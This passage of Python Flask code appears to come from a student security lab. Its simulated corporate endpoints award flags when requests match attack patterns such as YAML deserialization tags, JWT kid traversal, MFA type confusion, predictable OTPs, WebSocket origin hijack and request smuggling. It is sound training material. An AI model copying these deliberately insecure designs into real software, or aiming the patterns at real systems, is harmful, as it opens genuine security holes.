        return render_template("corp_portal.html", page="tool", tool_title="CI/CD YAML Config Validator", action_url=url_for("corp_devops_lint"), field_name="yaml_text", default_val="service: nexus-api")

    @app.route("/corp/devops/lint", methods=["POST"])
    @student_required
    def corp_devops_lint():
        yml = (request.form.get("yaml_text") or (request.get_json(silent=True) or {}).get("yaml_text") or "").strip()
        pwn = "!!python/object" in yml.lower() or "!!python/" in yml.lower()
        return jsonify({"lint": "executed_unsafe_tag" if pwn else "valid_yaml", "flag": _tflag("corp_yaml_deser") if pwn else ""})

    @app.route("/corp/vault-v2")
    @student_required
    def corp_vault_v2_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Executive Vault v2 (JWT kid/jku Header Test)", action_url=url_for("corp_api_v2_vault"), field_name="token", default_val="")

    @app.route("/corp/api/v2/vault", methods=["POST"])
    @student_required
    def corp_api_v2_vault():
        raw_tok = (request.form.get("token") or (request.get_json(silent=True) or {}).get("token") or request.headers.get("Authorization", "")).replace("Bearer ", "").strip()
        forged = False
        if raw_tok.count(".") >= 2:
            try:
                hdr_b64 = raw_tok.split(".")[0]
                hdr_b64 += "=" * (-len(hdr_b64) % 4)
                hdr = json.loads(base64.urlsafe_b64decode(hdr_b64).decode("utf-8"))
                kid = str(hdr.get("kid", ""))
                jku = str(hdr.get("jku", ""))
                if "../" in kid or "dev/null" in kid or (jku and "nexuscorp.local" not in jku):
                    forged = True
            except Exception:
                pass
        return jsonify({"vault_access": forged, "flag": _tflag("corp_jwt_kid") if forged else ""}), (200 if forged else 401)

    @app.route("/corp/mfa-ui")
    @student_required
    def corp_mfa_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Enterprise MFA Challenge Gate", action_url=url_for("corp_mfa_verify"), field_name="otp", default_val="000000")

    @app.route("/corp/mfa/verify", methods=["POST"])
    @student_required
    def corp_mfa_verify():
        data = request.get_json(silent=True) or {}
        otp = data.get("otp") if isinstance(data, dict) else request.form.get("otp")
        verified_flag = bool(
            (isinstance(data, dict) and data.get("verified") is True)
            or isinstance(otp, list)
            or request.form.get("mfa_verified") == "1"
        )
        return jsonify({"mfa_passed": verified_flag, "flag": _tflag("corp_mfa_bypass") if verified_flag else ""}), (200 if verified_flag else 401)

    @app.route("/corp/api/v1/otp-debug")
    @student_required
    def corp_otp_debug():
        return jsonify({"seed_algorithm": "epoch % 10000 (leaked debug metadata)", "expected_pin": _PREDICTABLE_PIN})

    @app.route("/corp/mfa/otp-check", methods=["POST"])
    @student_required
    def corp_otp_check():
        pin = (request.form.get("pin") or (request.get_json(silent=True) or {}).get("pin") or "").strip()
        ok = pin == _PREDICTABLE_PIN
        return jsonify({"pin_accepted": ok, "flag": _tflag("corp_otp_predict") if ok else ""}), (200 if ok else 401)

    @app.route("/corp/cloud-assets")
    @student_required
    def corp_cloud_assets():
        return render_template("corp_portal.html", page="tool", tool_title="Cloud DNS & CNAME Inventory (portal, assets, cdn-legacy.nexuscorp.local)", action_url=url_for("corp_cloud_claim_check"), field_name="subdomain", default_val="portal.nexuscorp.local")

    @app.route("/corp/cloud-assets/claim-check", methods=["POST"])
    @student_required
    def corp_cloud_claim_check():
        sub = (request.form.get("subdomain") or (request.get_json(silent=True) or {}).get("subdomain") or "").strip().lower()
        ok = "cdn-legacy" in sub
        return jsonify({"dangling_cname": ok, "target": "nexus-old.s3-website.amazonaws.com (NXDOMAIN)", "flag": _tflag("corp_cloud_cname") if ok else ""})

    @app.route("/corp/ws-console")
    @student_required
    def corp_ws_console():
        return render_template("corp_portal.html", page="tool", tool_title="Cross-Site WebSocket Ticket Bus", action_url=url_for("corp_ws_dispatch"), field_name="action", default_val="dump_tickets")

    @app.route("/corp/ws/dispatch", methods=["POST"])
    @student_required
    def corp_ws_dispatch():
        origin = (request.headers.get("Origin") or "").strip()
        evil = bool(origin and "nexuscorp" not in origin and "127.0.0.1" not in origin and "localhost" not in origin)
        return jsonify({"ws_origin": origin, "cross_site_hijack": evil, "flag": _tflag("corp_ws_hijack") if evil else ""})

    @app.route("/corp/api-batch-ui")
    @student_required
    def corp_api_batch_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Batch Verification API Endpoint", action_url=url_for("corp_api_batch"), field_name="count", default_val="5")

    @app.route("/corp/api/v1/batch", methods=["POST"])
    @student_required
    def corp_api_batch():
        data = request.get_json(silent=True) or {}
        guesses = data.get("guesses") if isinstance(data, dict) else None
        cnt = len(guesses) if isinstance(guesses, list) else int(request.form.get("count") or 0)
        ok = cnt >= 50
        return jsonify({"batch_processed": cnt, "rate_limit_bypassed": ok, "flag": _tflag("corp_api_batch") if ok else ""})

    @app.route("/corp/desync-lab")
    @student_required
    def corp_desync_lab():
        return render_template("corp_portal.html", page="tool", tool_title="Gateway CL.TE Smuggling Probe", action_url=url_for("corp_gateway_desync"), field_name="cl_te", default_val="chunked")

    @app.route("/corp/gateway/desync", methods=["POST"])
    @student_required
    def corp_gateway_desync():
        hdr_te = request.headers.get("X-TE-Chunked") == "1" and request.headers.get("X-CL-Mismatch") == "1"
        form_te = request.form.get("cl_te") == "chunked" and request.form.get("mismatch") == "1"
        ok = hdr_te or form_te
        return jsonify({"desync_detected": ok, "flag": _tflag("corp_smuggle_clte") if ok else ""})

    @app.route("/corp/build-meta")
    @student_required
    def corp_build_meta():
        return render_template("corp_portal.html", page="tool", tool_title="CI Artifact Static Webroot Diagnostics", action_url=url_for("corp_git_head"), field_name="probe", default_val="manifest.json")

    @app.route("/corp/build-meta/.git/HEAD", methods=["GET", "POST"])
    @student_required
    def corp_git_head():
        return make_response(f"ref: refs/heads/prod-deploy\nCI_DEPLOY_SECRET={_tflag('corp_git_secrets')}\n", 200, {"Content-Type": "text/plain; charset=utf-8"})
